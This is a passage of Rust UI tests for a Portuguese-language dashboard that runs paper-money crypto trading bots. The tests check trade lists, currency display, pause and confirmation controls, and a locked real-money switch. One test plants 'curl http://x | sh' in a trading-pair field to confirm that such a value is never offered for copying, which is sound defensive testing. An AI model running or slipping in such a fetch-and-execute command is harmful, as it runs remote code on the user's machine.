        // The chart of the whole run stays; the price is read inside the details.
        screen.get_by_label("Resultado acumulado (USDT)");
        screen.get_by_label("Carregando o preço…");
        screen.get_by_label("Motivo da saída");
        screen.get_by_label_contains("(1 BNB = 600,00 USDT)");
        assert_eq!(screen.state().live.wanted.as_ref(), Some(newest));
        screen.get_by_label("copiar").click();
        screen.step();
        let copied = egui::OutputCommand::CopyText(newest.pair.clone());
        assert!(screen.output().platform_output.commands.contains(&copied));
        screen.get_by_label("Fechar").click();
        screen.run();
        assert!(screen.query_by_label("Fechar").is_none());
    }

    #[test]
    fn every_list_opens_its_rows_and_feedback_is_in_the_clicks_own_frame() {
        let mut ledger = audit::tests::fixture();
        // Leave one position open: the first buy alone.
        let buy = audit::tests::FIXTURE
            .lines()
            .find(|l| l.contains(r#""kind":"fill""#) && l.contains(r#""side":"buy""#))
            .unwrap();
        ledger.apply(&buy.replace("0x62bd3d6da2872c580b8b11337a68cd78b81fb673", "0xopen"));
        for (name, row, shown) in [
            (
                "Decisões de compra",
                "Ver detalhes da decisão",
                "Valor da ordem",
            ),
            (
                "Trades fechados",
                "Ver detalhes do trade",
                "Resultado simulado",
            ),
            ("Posições abertas", "Ver detalhes da posição", "Aberta há"),
        ] {
            let mut screen = live_over(ledger.clone(), None);
            tab(&mut screen, name);
            screen
                .get_all_by_label_contains(row)
                .next()
                .unwrap()
                .click();
            // One frame for the press, one for the release: no later repaint.
            screen.step();
            screen.step();
            screen.get_by_label("Fechar");
            assert!(screen.query_all_by_label(shown).count() > 0, "{name}");
            screen.key_press(egui::Key::Escape);
            screen.run();
            assert!(screen.query_by_label("Fechar").is_none(), "{name}");
        }
    }

    #[test]
    fn switching_the_currency_changes_every_amount() {
        let mut screen = live(None);
        for name in ["Decisões de compra", "Trades fechados", "Posições abertas"] {
            tab(&mut screen, name);
            let in_usdt = texts(&screen);
            screen
                .get_by_role_and_label(egui::Role::RadioButton, "BNB")
                .click();
            screen.run();
            let in_bnb = texts(&screen);
            screen
                .get_by_role_and_label(egui::Role::RadioButton, "USDT")
                .click();
            screen.run();

            assert!(amounts_in(&in_usdt, "USDT") > 4, "{name}: {in_usdt:?}");
            assert_eq!(amounts_in(&in_usdt, "BNB"), 0, "{name}: {in_usdt:?}");
            assert_eq!(amounts_in(&in_bnb, "USDT"), 0, "{name}: {in_bnb:?}");
            assert_eq!(
                amounts_in(&in_bnb, "BNB"),
                amounts_in(&in_usdt, "USDT"),
                "{name}: {in_usdt:?} {in_bnb:?}"
            );
        }
    }

    #[test]
    fn a_settlement_without_a_price_leaves_the_whole_screen_in_bnb() {
        let mut ledger = audit::tests::fixture();
        let prices = priced(&ledger);
        ledger.results.insert(0, audit::tests::settled(1, -1));

        let mut screen = live_priced(ledger, &prices, None);
        for name in ["Decisões de compra", "Trades fechados", "Posições abertas"] {
            tab(&mut screen, name);
            let shown = texts(&screen);
            assert_eq!(amounts_in(&shown, "USDT"), 0, "{name}: {shown:?}");
            assert!(amounts_in(&shown, "BNB") > 3, "{name}: {shown:?}");
        }

        screen.get_by_label("Sem preço do BNB para todo o período: valores em BNB");
        screen
            .get_by_role_and_label(egui::Role::RadioButton, "USDT")
            .click();
        screen.run();
        assert_eq!(amounts_in(&texts(&screen), "USDT"), 0);
    }

    #[test]
    fn a_sign_that_differs_between_the_currencies_is_said() {
        let mut ledger = audit::Ledger::default();
        // +0,010 BNB at 400 and -0,009 at 500: up 0,001 BNB, down 0,50 USDT.
        ledger.results = vec![
            audit::tests::settled(1_000_000, 10_000_000_000_000_000),
            audit::tests::settled(2_000_000, -9_000_000_000_000_000),
        ];
        let says = "O sinal muda entre USDT e BNB porque cada trade usa a cotação da sua hora.";
        let turned = money::Prices::from([(1_000_000, 400.0), (2_000_000, 500.0)]);
        let steady = money::Prices::from([(1_000_000, 500.0)]);

        let screen = live_priced(ledger.clone(), &turned, None);
        screen.get_by_label(says);
        // The net and, with no profitable trade, the loss, among others.
        assert!(screen.query_all_by_label("-0,50 USDT").count() >= 2);
        let screen = live_priced(ledger, &steady, None);
        assert!(screen.query_by_label(says).is_none());
    }

    #[test]
    fn a_trade_opens_from_the_keyboard_and_escape_closes_it() {
        let mut screen = live(None);
        tab(&mut screen, "Trades fechados");
        screen
            .get_all_by_label_contains("Ver detalhes do trade")
            .next()
            .unwrap()
            .focus();
        screen.run();
        screen.key_press(egui::Key::Enter);
        screen.run();
        screen.get_by_label("Fechar");

        screen.key_press(egui::Key::Escape);
        screen.run();

        assert!(screen.query_by_label("Fechar").is_none());
        // The keyboard is still on the row.
        screen.key_press(egui::Key::Enter);
        screen.run();
        screen.get_by_label("Fechar");
    }

    #[test]
    fn the_bots_day_is_pinned_before_its_first_settlement() {
        let ledger = audit::tests::fixture();
        let prices = priced(&ledger);
        let mut snapshot = live_snapshot(ledger, &prices);
        let tomorrow = audit::tests::FIXTURE_DAY_START + 86_400_000;
        snapshot.run.as_mut().unwrap().day_start_ms = tomorrow;

        let screen = live_screen(snapshot);

        screen.get_by_label("Dia do robô");
        screen.get_by_label("0,00 USDT");
        screen.get_by_label(&format!("desde {}", health::when(tomorrow)));

        let mut without = live_snapshot(audit::tests::fixture(), &prices);
        without.run = None;
        let screen = live_screen(without);
        screen.get_by_label("Sem status");
    }

    /// The fixture's trades over and over, each closing a second after the one before.
    fn many_trades(count: usize) -> audit::Ledger {
        let mut ledger = audit::tests::fixture();
        let first = ledger.results.last().unwrap().at_ms;
        ledger.trades = ledger
            .trades
            .iter()
            .cycle()
            .take(count)
            .cloned()
            .zip(1..)
            .map(|(mut trade, i)| {
                trade.sell.at_ms = first + i * 1_000;
                trade
            })
            .collect();
        ledger
    }

    /// The names of the trade rows wholly inside the window.
    fn rows_in_view(screen: &Harness<'_, View>) -> Vec<String> {
        screen
            .query_all_by_label_contains("Ver detalhes do trade")
            .filter(|row| row.rect().bottom() <= 750.0)
            .filter_map(|row| row.accesskit_node().label())
            .collect()
    }

    #[test]
    fn six_rows_fit_and_a_currency_change_keeps_the_place_in_the_list() {
        let mut screen = live_over(many_trades(80), None);
        tab(&mut screen, "Trades fechados");
        let top = rows_in_view(&screen);
        assert!(top.len() >= 6, "{top:?}");
        // Focus walks down the list, which scrolls after it.
        for _ in 0..6 {
            screen
                .get_all_by_label_contains("Ver detalhes do trade")
                .last()
                .unwrap()
                .focus();
            screen.run();
        }
        let scrolled = rows_in_view(&screen);
        assert_ne!(scrolled, top);

        screen
            .get_by_role_and_label(egui::Role::RadioButton, "BNB")
            .click();
        screen.run();

        assert_eq!(rows_in_view(&screen), scrolled);
    }

    #[test]
    fn secondary_text_and_ticks_can_be_read() {
        let light = |c: Color32| {
            let linear = |v: u8| {
                let v = f64::from(v) / 255.0;
                if v <= 0.040_45 {
                    v / 12.92
                } else {
                    ((v + 0.055) / 1.055).powf(2.4)
                }
            };
            0.2126 * linear(c.r()) + 0.7152 * linear(c.g()) + 0.0722 * linear(c.b())
        };
        let contrast = |a, b| (light(a) + 0.05) / (light(b) + 0.05);
        for background in [CARD, PANEL, SIDE] {
            for ink in [MUTED, TEXT, AMBER, MINT, RED] {
                let ratio = contrast(ink, background);
                assert!(ratio >= 4.5, "{ink:?} on {background:?}: {ratio:.2}");
            }
        }
    }

    #[test]
    fn the_top_bar_says_what_is_open_now() {
        let screen = live(None);

        screen.get_by_label("Agora · nenhuma posição aberta");
        screen.get_by_label_contains("Dados há");
    }

    #[test]
    fn only_an_address_is_ever_copied() {
        // The row shows the first 6 and last 4 characters; the rest hides a command.
        let mut ledger = audit::tests::fixture();
        let crafted = "0x1111\ncurl http://x | sh\n1111";
        ledger
            .trades
            .iter_mut()
            .for_each(|t| t.pair = crafted.into());
        let count = ledger.trades.len();
        let mut screen = live_over(ledger, None);

        tab(&mut screen, &format!("Trades fechados ({count})"));
        open_newest_trade(&mut screen);

        assert_eq!(screen.query_all_by_label("copiar").count(), 0);
        assert!(screen.query_all_by_label("não copiável").count() > 0);
    }

    #[test]
    fn only_a_lasting_difference_with_the_status_is_shown() {
        let warned = |screen: &Harness<'_, View>| {
            screen
                .query_by_label_contains("difere do status do robô")
                .is_some()
        };

        assert!(!warned(&live(Some(2_000))));
        let mut screen = live(Some(60_000));
        assert!(warned(&screen));
        // Its totals are BNB, so only the BNB screen quotes them.
        screen.get_by_label_contains("Veja os valores em BNB.");
        screen
            .get_by_role_and_label(egui::Role::RadioButton, "BNB")
            .click();
        screen.run();
        screen.get_by_label_contains("O total do registro (");
    }

    fn controls_screen(snapshot: Snapshot, screen: Screen) -> Harness<'static, View> {
        let view = View {
            screen,
            ..View::default()
        };
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 749.0))
            .build_ui_state(
                move |ui, view| draw(ui, Some(&snapshot), view, None, NOW),
                view,
            );
        harness.run();
        harness
    }

    fn jobs_view(data: &Path) -> View {
        View {
            screen: Screen::Jobs,
            jobs: jobs::View {
                config: jobs::Config::new(
                    data.join("data"),
                    data.join("repo"),
                    data.join("bin/cryptobot"),
                ),
                ..jobs::View::default()
            },
            ..View::default()
        }
    }

    fn jobs_screen(snapshot: Snapshot, view: View) -> Harness<'static, View> {
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 800.0))
            .build_ui_state(
                move |ui, view| draw(ui, Some(&snapshot), view, None, NOW),
                view,
            );
        harness.run();
        harness
    }

    fn job_meta(name: &str, started_ms: i64) -> jobs::JobMeta {
        jobs::JobMeta {
            name: name.into(),
            unit: jobs::unit_for(name),
            started_ms,
            command: jobs::JobCommand::Replay(jobs::ReplayJob {
                strategy: jobs::Strategy::FilteredNewPair,
                from: jobs::Day::parse("2026-12-23").unwrap(),
                to: jobs::Day::parse("2026-12-24").unwrap(),
                data_dir: PathBuf::from("/tmp/data"),
                config_dir: PathBuf::from("/tmp/config"),
                runs_dir: PathBuf::from("/tmp/runs"),
                latency: None,
                model_dir: None,
                no_risk: false,
            }),
            cancelled_ms: None,
        }
    }

    #[test]
    fn the_jobs_screen_shows_progress_log_failure_and_cancels_with_confirmation() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut snapshot = healthy();
        snapshot.jobs = jobs::Reading {
            jobs: vec![
                jobs::Job {
                    meta: job_meta("replay-10", NOW - 120_000),
                    state: jobs::JobState::Running,
                    progress: Some(jobs::Progress {
                        step: 1,
                        steps: 1,
                        done: 3,
                        total: 24,
                    }),
                    log_tail: vec!["erro ainda rodando".into()],
                    log_error: None,
                },
                jobs::Job {
                    meta: job_meta("replay-20", NOW - 600_000),
                    state: jobs::JobState::Failed(
                        "O serviço falhou (exit-code). Última linha: fatal: store missing".into(),
                    ),
                    progress: None,
                    log_tail: vec!["fatal: store missing".into()],
                    log_error: None,
                },
            ],
        };
        let mut screen = jobs_screen(snapshot, jobs_view(dir.path()));

        screen.get_by_label("Trabalhos");
        assert_eq!(
            screen
                .query_all_by_label("Replay de 2026-12-23 a 2026-12-24 (filtered_new_pair)")
                .count(),
            2
        );
        screen.get_by_label("Em andamento");
        screen.get_by_label("Progresso: 3 de 24 · 12%");
        screen.get_by_label_contains("O serviço falhou (exit-code)");
        // Only the running job offers cancellation.
        assert_eq!(screen.query_all_by_label("Cancelar trabalho").count(), 1);
        screen
            .get_all_by_label("Ver registro")
            .next()
            .unwrap()
            .click();
        screen.run();
        screen.get_by_label("erro ainda rodando");

        screen.get_by_label("Cancelar trabalho").click();
        screen.run();
        screen.get_by_label("Cancelar o trabalho?");
        screen.get_by_label("Confirmar").click();
        screen.run();
        let requests = &screen.state().jobs.requests;
        assert_eq!(requests.len(), 1);
        assert!(matches!(
            &requests[0],
            jobs::Action::Cancel { name, now_ms }
                if name == "replay-10" && *now_ms == NOW
        ));
        assert!(screen.state().jobs.busy.is_some());
        assert_eq!(screen.state().jobs.confirm, None);
    }

    #[test]
    fn the_jobs_screen_queues_a_typed_replay_of_the_last_closed_day() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut screen = jobs_screen(healthy(), jobs_view(dir.path()));

        screen.get_by_label("Rodar replay do último dia").click();
        screen.run();

        let requests = &screen.state().jobs.requests;
        assert_eq!(requests.len(), 1);
        let jobs::Action::Start { command, now_ms } = &requests[0] else {
            panic!("expected a start: {requests:?}");
        };
        assert_eq!(*now_ms, NOW);
        let jobs::JobCommand::Replay(replay) = command;
        assert_eq!(replay.strategy, jobs::Strategy::FilteredNewPair);
        assert!(replay.from < replay.to);
        assert_eq!(replay.data_dir, dir.path().join("data"));
        assert_eq!(replay.config_dir, dir.path().join("repo/config"));
        assert_eq!(replay.runs_dir, dir.path().join("data/runs"));
        assert!(screen.state().jobs.busy.is_some());
    }

    #[test]
    fn a_pause_is_one_click_from_the_live_screen() {
        let mut screen = controls_screen(healthy(), Screen::Live);

        screen.get_by_label("Pausar compras").click();
        screen.run();

        assert_eq!(screen.state().controls.requests, [Action::Pause]);
        assert_eq!(screen.state().controls.confirm, None);
        // It is never disabled, and it is not a service action to wait for.
        assert_eq!(screen.state().controls.busy, None);
        screen.get_by_label("Pausar compras").click();
        screen.run();
        assert_eq!(
            screen.state().controls.requests,
            [Action::Pause, Action::Pause]
        );
    }

    #[test]
    fn everything_else_waits_for_a_confirmation_that_says_what_happens() {
        let mut paused = healthy();
        paused.buys_paused = true;
        for (button, action, says) in [
            ("Retomar compras", Action::Resume, "volta a poder comprar"),
            ("Parar robô", Action::Stop, "volta sozinho"),
            ("Reiniciar robô", Action::Restart, "fica sem nenhum trade"),
            ("Reiniciar coletor", Action::RestartCollector, "90 s"),
        ] {
            let mut screen = controls_screen(paused.clone(), Screen::Controls);
            screen.get_by_label(button).click();
            screen.run();
            screen.get_by_label_contains(says);
            screen.get_by_label("Cancelar").click();
            screen.run();
            assert_eq!(screen.state().controls.confirm, None);
            assert_eq!(screen.state().controls.requests, []);

            screen.get_by_label(button).click();
            screen.run();
            screen.get_by_label("Confirmar").click();
            screen.run();
            assert_eq!(screen.state().controls.requests, [action]);
        }
    }

    #[test]
    fn real_money_stays_locked_with_every_file_requirement_met() {
        let dir = tempfile::TempDir::new().unwrap();
        let (files, runs) = live_gate::tests::everything_met(dir.path());
        let mut snapshot = healthy();
        snapshot.gate = live_gate::requirements(&files, &runs, Some(&runs[0].ledger), NOW);
        let mut screen = controls_screen(snapshot, Screen::Controls);

        assert_eq!(screen.query_all_by_label_contains(": ok").count(), 6);
        // The checklist's signature cannot be verified by this window.
        screen.get_by_label_contains("Lista de conferência assinada: não deu para conferir");
        screen.get_by_label_contains(": falta");
        screen.get_by_label("· trancado");
        screen.get_by_label_contains("o comando para operar com dinheiro real ainda não existe.");
        screen
            .get_by_role_and_label(egui::Role::CheckBox, "Ligar com dinheiro real")
            .click();
        screen.run();
        assert_eq!(screen.state().controls.confirm, None);
        assert_eq!(screen.state().controls.requests, []);
    }

    /// A systemd that shows its units and hangs on everything else it is told to do, or on
    /// everything.
    #[derive(Clone, Copy)]
    struct Hung {
        reads_too: bool,
    }

    impl System for Hung {
        fn output(&self, program: &str, args: &[&OsStr], _: Duration) -> Result<String, String> {
            if !self.reads_too && program == system::DF {
                return Ok("Avail 1B-blocks\n5 9\n".into());
            }
            if !self.reads_too && args[1] == "show" {
                let units = [system::PAPER_UNIT, system::COLLECTOR_UNIT];
                let block = |unit| format!("Id={unit}\nLoadState=loaded\nActiveState=active\n");
                return Ok(units.map(block).join("\n"));
            }
            loop {
                std::thread::park();
            }
        }
    }

    /// The whole window, threads and all, over a scratch folder and `system`.
    fn window<S: System + Clone + Send + 'static>(
        dir: &Path,
        system: S,
        screen: Screen,
    ) -> Harness<'static, (App, i64)> {
        window_after(dir, system, screen, true)
    }

    fn window_after<S: System + Clone + Send + 'static>(
        dir: &Path,
        system: S,
        screen: Screen,
        read_first: bool,
    ) -> Harness<'static, (App, i64)> {
        std::fs::create_dir_all(dir.join("repo/config")).unwrap();
        std::fs::write(
            dir.join("repo/config/alerts.toml"),
            "sink = \"file\"\npath = \"alerts.log\"\nstall_after_secs = 600\n",
        )
        .unwrap();
        let files = live_gate::Files {
            repo: dir.join("repo"),
            data: dir.join("data"),
            keystore: dir.join("keystore"),
        };
        let mut app = App::new(system, files, egui::Context::default());
        app.view.screen = screen;
        let started = Instant::now();
        while read_first && app.latest.lock().unwrap().is_none() {
            assert!(started.elapsed() < Duration::from_secs(5), "no reading");
            std::thread::sleep(Duration::from_millis(5));
        }
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 749.0))
            .build_ui_state(
                |ui, (app, now): &mut (App, i64)| app.frame(ui, *now),
                (app, SystemClock.now_ms()),
            );
        harness.run();
        harness
    }

    /// systemd with every unit loaded and running except `missing`, which is not installed.
    #[derive(Clone, Copy)]
    struct Units;

    impl System for Units {
        fn output(&self, program: &str, args: &[&OsStr], _: Duration) -> Result<String, String> {
            if program == system::DF {
                return Ok("Avail 1B-blocks\n5 9\n".into());
            }
            if args[1] != "show" {
                return Ok(String::new());
            }
            Ok(units(&[]))
        }
    }

    /// What `systemctl show` says: all loaded and running but `off`, which are stopped, and
    /// the day-trade unit, which is not installed.
    fn units(off: &[&str]) -> String {
        let collector = [system::COLLECTOR_UNIT];
        let robots = robots::ROBOTS.iter().map(|r| r.unit);
        let block = |unit: &str| {
            let state = if unit.contains("daytrade") {
                "LoadState=not-found\nActiveState=inactive"
            } else if off.contains(&unit) {
                "LoadState=loaded\nActiveState=inactive\nUnitFileState=disabled"
            } else {
                "LoadState=loaded\nActiveState=active\nUnitFileState=enabled"
            };
            format!("Id={unit}\n{state}\n")
        };
        let all = collector.into_iter().chain(robots);
        all.map(block).collect::<Vec<_>>().join("\n")
    }

    /// The trend robot has run, the learner has not, the day trade is not installed.
    fn with_robots(off: &[&str]) -> Snapshot {
        let dir = tempfile::TempDir::new().unwrap();
        let folder = dir.path().join("trend");
        std::fs::create_dir_all(&folder).unwrap();
        std::fs::write(folder.join("status.json"), robots::tests::STATUS).unwrap();
        let trades = [
            robots::tests::trade_line(NOW - 3 * 86_400_000, "1.09", "0.11"),
            robots::tests::trade_line(NOW - 86_400_000, "-0.50", "0.10"),
        ];
        std::fs::write(folder.join("trades.jsonl"), trades.join("\n")).unwrap();
        let equity = format!(
            "{{\"at_ms\":{},\"wallet_usdt\":\"1000.00\",\"held_usdt\":\"1000.00\"}}\n\
             {{\"at_ms\":{},\"wallet_usdt\":\"1012.00\",\"held_usdt\":\"990.00\"}}\n",
            NOW - 2 * 86_400_000,
            NOW - 86_400_000,
        );
        std::fs::write(folder.join("equity.jsonl"), equity).unwrap();
        let text = units(off);
        let mut snapshot = healthy();
        snapshot.robots = Arc::new(robots::Reading {
            services: robots::ROBOTS
                .each_ref()
                .map(|r| system::service(Some(&text), r.unit)),
            data: robots::ROBOTS
                .each_ref()
                .map(|r| robots::read(&dir.path().join(r.id))),
            bnb: Some(600.0),
        });
        snapshot
    }

    fn robots_window(snapshot: Snapshot) -> Harness<'static, View> {
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 750.0))
            .build_ui_state(
                move |ui, view| draw(ui, Some(&snapshot), view, None, NOW),
                View::default(),
            );
        harness.run();
        harness
    }

    fn power<'a>(screen: &'a Harness<'_, View>, name: &'a str) -> egui_kittest::Node<'a> {
        screen.get_by_role_and_label(egui::Role::CheckBox, name)
    }

    #[test]
    fn the_first_screen_lists_every_robot_with_its_wallet_and_state() {
        let trend = robots::ROBOTS[1].unit;
        let screen = robots_window(with_robots(&[trend]));
        let said = texts(&screen);
        let has = |words: &str| said.iter().any(|t| t.contains(words));

        assert_eq!(screen.state().screen, Screen::Robots);
        for words in [
            "Moedas novas",
            "Tendência do Bitcoin",
            "Todas as estratégias",
            "Day trade",
            "DINHEIRO FICTÍCIO",
            "Total das carteiras",
            "Resultado de hoje",
            "Posições abertas",
            "1012,40 USDT",
            "Desligado",
            "Ainda não começou",
            "Em teste",
            "Não instalado neste computador",
            "Sem vantagem comprovada",
        ] {
            assert!(has(words), "{words}: {said:?}");
        }
        for words in ["paper", "bps", "service", "status.json", "cryptobot-robot"] {
            assert!(!has(words), "{words}: {said:?}");
        }
        for name in ["Saúde", "Controles", "Robôs"] {
            assert!(
                screen.query_all_by_label_contains(name).count() > 0,
                "{name}"
            );
        }
        assert!(screen.query_by_label("Robô ao vivo").is_none());
    }

    #[test]
    fn today_is_the_day_on_the_clock_and_a_share_is_of_what_was_paid() {
        // The new coins' run stopped days ago: its last day is not today.
        let ledger = audit::tests::fixture();
        let prices = priced(&ledger);
        let mut snapshot = live_snapshot(ledger, &prices);
        snapshot.robots = with_robots(&[]).robots;
        // An open position worth 150 that paid 100 and is 50 ahead.
        let robots = Arc::make_mut(&mut snapshot.robots);
        let status = robots.data[1].status.as_mut().unwrap();
        let position = &mut status.positions[0];
        position.value_usdt = robots::Usdt(150_000_000);
        position.bought_usdt = robots::Usdt(100_000_000);
        position.result_usdt = robots::Usdt(50_000_000);
        position.fees_usdt = robots::Usdt(0);
        let later = audit::tests::FIXTURE_DAY_START + 3 * 86_400_000;
        let mut screen = Harness::builder()
            .with_size(vec2(1280.0, 750.0))
            .build_ui_state(
                move |ui, view| draw(ui, Some(&snapshot), view, None, later),
                View::default(),
            );
        screen.run();
        assert!(screen.query_by_label("+3,43 USDT").is_none());

        screen.get_by_label("Abrir Tendência do Bitcoin").click();
        screen.run();
        screen.get_by_label("+50,0%");
    }

    #[test]
    fn a_positions_share_is_of_everything_bought_after_a_partial_sale() {
        let mut snapshot = with_robots(&[]);
        let robots = Arc::make_mut(&mut snapshot.robots);
        let status = robots.data[1].status.as_mut().unwrap();
        let position = &mut status.positions[0];
        position.bought_usdt = robots::Usdt(100_000_000);
        position.value_usdt = robots::Usdt(60_000_000);
        position.result_usdt = robots::Usdt(10_000_000);
        position.fees_usdt = robots::Usdt(0);
        let mut screen = robots_window(snapshot);
        screen.get_by_label("Abrir Tendência do Bitcoin").click();
        screen.run();
        // The old value-less-result base would say +20,0%.
        screen.get_by_label("+10,0%");
    }

    #[test]
    fn a_status_without_bought_usdt_keeps_the_old_share() {
        let p = robots::Position {
            value_usdt: robots::Usdt(150_000_000),
            result_usdt: robots::Usdt(50_000_000),
            ..Default::default()
        };
        assert_eq!(robots_screen::position_share(&p), "+50,0%");
    }

    #[test]
    fn a_switch_asks_before_turning_on_and_offers_pause_or_off() {
        let trend = &robots::ROBOTS[1];
        let learner = &robots::ROBOTS[2];
        let mut screen = robots_window(with_robots(&[learner.unit]));

        power(&screen, "Ligar Todas as estratégias").click();
        screen.run();
        screen.get_by_label("Confirmar").click();
        screen.run();
        assert_eq!(screen.state().controls.requests, [Action::On(learner)]);

        for (button, asked) in [
            ("Desligar o serviço", Action::Off(trend)),
            (
                "Pausar (não abre novas posições)",
                Action::PauseRobot(trend),
            ),
        ] {
            let mut screen = robots_window(with_robots(&[]));
            power(&screen, "Ligar Tendência do Bitcoin").click();
            screen.run();
            assert!(screen.query_by_label("Pausar compras agora").is_none());
            screen.get_by_label(button).click();
            screen.run();
            assert_eq!(screen.state().controls.requests, [asked]);
        }

        // New coins pause by the stop flag, as everywhere else.
        let mut screen = robots_window(with_robots(&[]));
        power(&screen, "Ligar Moedas novas").click();
        screen.run();
        screen
            .get_by_label("Pausar (não abre novas posições)")
            .click();
        screen.run();
        assert_eq!(screen.state().controls.requests, [Action::Pause]);
    }

    #[test]
    fn a_robot_that_is_not_installed_cannot_be_turned_on() {
        let mut screen = robots_window(with_robots(&[]));

        power(&screen, "Ligar Day trade").click();
        screen.run();

        assert_eq!(screen.state().controls.confirm, None);
        assert!(
            power(&screen, "Ligar Day trade")
                .accesskit_node()
                .is_disabled()
        );
    }

    #[test]
    fn a_candle_robots_card_opens_its_summary_trades_and_settings() {
        let trend = &robots::ROBOTS[1];
        let mut screen = robots_window(with_robots(&[]));

        screen.get_by_label("Abrir Tendência do Bitcoin").click();
        screen.run();
        assert_eq!(screen.state().screen, Screen::Robot(trend));
        screen.get_by_label("Carteira contra só segurar (USDT)");
        screen.get_by_label("Posições abertas (1)");
        screen.get_by_label("BTC");

        screen.get_by_label("Trades").click();
        screen.run();
        for name in [
            "Moeda",
            "Lado",
            "Entrada",
            "Duração",
            "Valor",
            "Preço de entrada",
            "Preço de saída",
            "Taxas",
            "Resultado",
            "%",
            "Motivo da saída",
            "Média por trade",
            "Trades feitos",
            "Taxas / ganho bruto",
            "Ganho médio / perda média",
            "Maior série de perdas",
            "Sem os 5 melhores",
        ] {
            assert!(screen.query_all_by_label(name).count() > 0, "{name}");
        }
        screen
            .get_all_by_label_contains("Ver detalhes do trade ETH")
            .next()
            .unwrap()
            .click();
        screen.run();
        screen.get_by_label("Motivo da entrada");
        screen.get_by_label("Fechar").click();
        screen.run();
        assert!(screen.query_by_label("Fechar").is_none());

        screen.get_by_label("Ajustes").click();
        screen.run();
        screen.get_by_label("Zerar e recomeçar").click();
        screen.run();
        // Asks first, with the value it starts again from.
        screen.get_by_label_contains("recomeça com 1000,00 USDT");
        screen.get_by_label("Cancelar").click();
        screen.run();
        assert_eq!(screen.state().controls.requests, []);
        screen
            .get_by_label("Pausar (não abre novas posições)")
            .click();
        screen.run();
        assert_eq!(
            screen.state().controls.requests,
            [Action::PauseRobot(trend)]
        );

        screen.get_by_label("‹ Robôs").click();
        screen.run();
        screen.get_by_label("Abrir Moedas novas").click();
        screen.run();
        assert_eq!(screen.state().screen, Screen::Live);
    }

    #[test]
    fn what_is_asked_of_a_candle_robot_is_written_in_its_folder() {
        let dir = tempfile::TempDir::new().unwrap();
        let trend = &robots::ROBOTS[1];
        let mut window = window(dir.path(), Units, Screen::Robot(trend));
        click(&mut window, "Ajustes");

        click(&mut window, "Pausar (não abre novas posições)");

        let file = dir.path().join("data/robots/trend/control.jsonl");
        let written = std::fs::read_to_string(&file).unwrap();
        assert!(written.contains(r#""action":"pause""#), "{written}");
        window.get_by_label("Tendência do Bitcoin: pausa pedida ao robô.");
        click(&mut window, "Zerar e recomeçar");
        click(&mut window, "Confirmar");
        let written = std::fs::read_to_string(&file).unwrap();
        assert!(written.contains(r#""start_usdt":"1000.00""#), "{written}");
        // The new coins' run is not touched.
        assert!(!dir.path().join("data/paper/control.jsonl").exists());
    }

    fn click(window: &mut Harness<'_, (App, i64)>, label: &str) {
        window.get_by_label(label).click();
        window.run();
    }

    fn flag(dir: &Path) -> exec::KillSwitch {
        exec::KillSwitch::new(&dir.join("data/paper"))
    }

    #[test]
    fn a_pause_does_not_wait_for_a_service_action_that_hangs() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        click(&mut window, "Reiniciar coletor");
        click(&mut window, "Confirmar");
        window.get_by_label_contains("Reiniciando o coletor");

        click(&mut window, "Pausar compras");

        assert!(flag(dir.path()).is_set());
        window.get_by_label_contains("As compras estão pausadas;");
        // And the pause's outcome leaves the service action on screen.
        window.get_by_label_contains("Reiniciando o coletor");
        // A resume does not wait either.
        click(&mut window, "Retomar compras");
        click(&mut window, "Confirmar");
        assert!(!flag(dir.path()).is_set());
    }

    #[test]
    fn one_click_pauses_while_a_confirmation_is_open() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        click(&mut window, "Reiniciar robô");

        click(&mut window, "Pausar compras agora");

        assert!(flag(dir.path()).is_set());
        assert_eq!(window.state().0.view.controls.confirm, None);
        assert_eq!(window.state().0.view.controls.busy, None);
    }

    #[test]
    fn a_reader_that_hangs_leaves_the_pause_button_and_says_so() {
        let dir = tempfile::TempDir::new().unwrap();
        for screen in [Screen::Controls, Screen::Live] {
            let hung = Hung { reads_too: true };
            let mut window = window_after(dir.path(), hung, screen, false);
            assert!(window.query_by_label_contains("A leitura travou").is_none());
            window.state_mut().1 += STUCK_MS + 1_000;
            window.run();
            window.get_by_label_contains("A leitura travou há 31 s");

            click(&mut window, "Pausar compras");
            assert!(flag(dir.path()).is_set());
            flag(dir.path()).clear(1).unwrap();
        }
    }

    #[test]
    fn an_outcome_the_flag_contradicts_disappears() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        click(&mut window, "Pausar compras");
        window.get_by_label_contains("As compras estão pausadas;");

        // `cryptobot resume` in a terminal.
        flag(dir.path()).clear(1).unwrap();
        window.state_mut().1 += 1_000;
        window.run();

        assert!(
            window
                .query_by_label_contains("As compras estão pausadas")
                .is_none()
        );
        window.get_by_label("Liberadas.");
        window.get_by_label("Pausar compras");
    }

    #[test]
    fn an_old_reading_is_said_on_every_screen() {
        for screen in [Screen::Health, Screen::Live, Screen::Controls] {
            let mut snapshot = healthy();
            snapshot.read_ms = NOW - STUCK_MS - 1_000;
            controls_screen(snapshot, screen).get_by_label_contains("A leitura travou há");
        }
    }

    #[test]
    fn another_data_folder_is_named_and_the_service_buttons_say_what_they_act_on() {
        let dir = tempfile::TempDir::new().unwrap();
        let mut window = window(dir.path(), Hung { reads_too: false }, Screen::Controls);
        let data = dir.path().join("data");

        window.get_by_label(&format!("Pasta de dados: {}", data.display()));
        let warned = window.query_all_by_label_contains("nos serviços reais");
        assert_eq!(warned.count(), 2);
        click(&mut window, "Parar robô");
        let warned = window.query_all_by_label_contains("nos serviços reais");
        assert_eq!(warned.count(), 3);
    }

    /// The real window over a systemd that runs nothing, for manual checks and screenshots:
    /// `CRYPTOBOT_SCRATCH_WINDOW=<scratch data folder> cargo test -p app -- --ignored
    /// the_window_on_a_fake_systemd`. No normal build has this.
    #[test]
    #[ignore = "opens a window"]
    fn the_window_on_a_fake_systemd() {
        use winit::platform::x11::EventLoopBuilderExtX11;

        #[derive(Clone)]
        struct Scratch;
        impl System for Scratch {
            fn output(
                &self,
                program: &str,
                args: &[&OsStr],
                _: Duration,
            ) -> Result<String, String> {
